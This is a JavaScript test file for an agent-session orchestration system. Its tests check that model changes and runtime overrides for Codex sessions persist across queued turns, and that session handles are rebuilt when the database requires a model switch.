async function runNamedCodexTurn(r, id, clientId) {
  const text = `work ${clientId}`;
  await r.h.queue.enqueue(id, { clientId, text });
  await waitFor(() =>
    r.h.maker.sessions.get(id)?.sent.includes(text) || Boolean(r.h.queue.projection(id).error));
  const failure = r.h.queue.projection(id).error;
  assert.equal(failure ?? null, null, `unexpected send failure on ${clientId}: ${JSON.stringify(failure)}`);
  const session = r.h.maker.sessions.get(id);
  r.db.db.prepare('UPDATE sessions SET sdk_session_id = ? WHERE id = ?').run(`native-${clientId}`, id);
  const stamp = { sessionTurnGeneration: session.generation, sessionInstanceId: session.instanceId };
  session.emit({ type: 'status', data: { isRunning: true }, ...stamp });
  session.emit({ type: 'done', data: {}, ...stamp });
  await waitFor(() => r.h.queue.projection(id).active === null || r.h.queue.projection(id).active === undefined);
  return session;
}

test('Codex setSessionRuntimeForControl same-provider switch persists and survives subsequent queued sends', async t => {
  const r = await modelChangeRuntime(t, { agent: 'codex' });
  r.h.maker.requiresCodexThreadHostTransfer = async () => false;
  const id = 'codex-same-provider-persist';
  await r.createTask(id);
  r.db.db.prepare('UPDATE sessions SET model = ? WHERE id = ?').run('small', id);
  const first = installCodexRebuildGuard(await runNamedCodexTurn(r, id, 'turn-1'));
  assert.equal(first.model, 'small');

  const applied = await r.selection.setSessionRuntimeForControl({
    targetSessionId: id,
    expectedGeneration: 0,
    patch: { model: 'big' },
  }, () => {});
  assert.equal(applied.ok, true, JSON.stringify(applied));
  assert.equal(applied.status, 'applied');
  assert.equal(r.row(id).model, 'big');
  const profiles = await r.selection.readSessionRuntimeProfiles(id);
  assert.equal(profiles.baseline.model, 'big');
  assert.equal(profiles.effective.model, 'big');

  const second = installCodexRebuildGuard(await runNamedCodexTurn(r, id, 'turn-2'));
  assert.equal(second.model, 'big');
  const third = await runNamedCodexTurn(r, id, 'turn-3');
  assert.equal(third, second);
  assert.equal(third.model, 'big');
  assert.equal(r.h.queue.projection(id).error ?? null, null);
  assert.equal(r.userRows(id).length, 3);
});

test('Host send keeps an active non-persisted Codex runtime override on subsequent warm turns', async t => {
  const r = await modelChangeRuntime(t, { agent: 'codex' });
  r.h.maker.requiresCodexThreadHostTransfer = async () => false;
  const id = 'codex-fallback-override-warm';
  await r.createTask(id);
  r.db.db.prepare('UPDATE sessions SET model = ? WHERE id = ?').run('small', id);
  const first = installCodexRebuildGuard(await runNamedCodexTurn(r, id, 'turn-1'));
  assert.equal(first.model, 'small');

  await r.h.maker.closeSession(id);
  acceptSessionRuntimeMutation({
    sessionId: id,
    source: 'fallback',
    deferred: false,
    profile: { agentKind: 'codex', model: 'big', providerId: 'prov-a', effort: null, fastMode: false },
  });
  assert.equal(r.row(id).model, 'small');

  const second = installCodexRebuildGuard(await runNamedCodexTurn(r, id, 'turn-2'));
  assert.equal(second.model, 'big');
  const third = await runNamedCodexTurn(r, id, 'turn-3');
  assert.equal(third, second);
  assert.equal(third.model, 'big');
  assert.equal(r.row(id).model, 'small');
  assert.equal(r.h.queue.projection(id).error ?? null, null);
  assert.equal(r.userRows(id).length, 3);
});

test('Host send rebuilds an idle Codex handle when DB reconciliation requires a model switch rebuild', async t => {
  const r = await modelChangeRuntime(t, { agent: 'codex' });
  r.h.maker.requiresCodexThreadHostTransfer = async () => false;
  const id = 'codex-diverged-db-rebuild';
  await r.createTask(id);
  r.db.db.prepare('UPDATE sessions SET model = ? WHERE id = ?').run('small', id);
  const first = installCodexRebuildGuard(await runNamedCodexTurn(r, id, 'turn-1'));
  assert.equal(first.model, 'small');

  r.db.db.prepare('UPDATE sessions SET model = ? WHERE id = ?').run('big', id);
  const closeReasons = [];
  const baseCloseSession = r.h.maker.closeSession.bind(r.h.maker);
  const baseCloseIfCurrent = r.h.maker.closeSessionIfCurrent.bind(r.h.maker);
  r.h.maker.closeSession = async (targetId, reason = 'requested') => {
    closeReasons.push(['closeSession', targetId, reason]);
    return baseCloseSession(targetId, reason);
  };
  r.h.maker.closeSessionIfCurrent = async (targetSession, reason = 'requested', opts) => {
    closeReasons.push(['closeSessionIfCurrent', targetSession, reason]);
    return baseCloseIfCurrent(targetSession, reason, opts);
  };
  const second = await runNamedCodexTurn(r, id, 'turn-2');
  assert.notEqual(second, first);
  assert.deepEqual(closeReasons, [['closeSessionIfCurrent', first, 'runtime-refresh']]);
  assert.equal(second.model, 'big');
  assert.equal(r.h.queue.projection(id).error ?? null, null);
  assert.equal(r.userRows(id).length, 2);
});
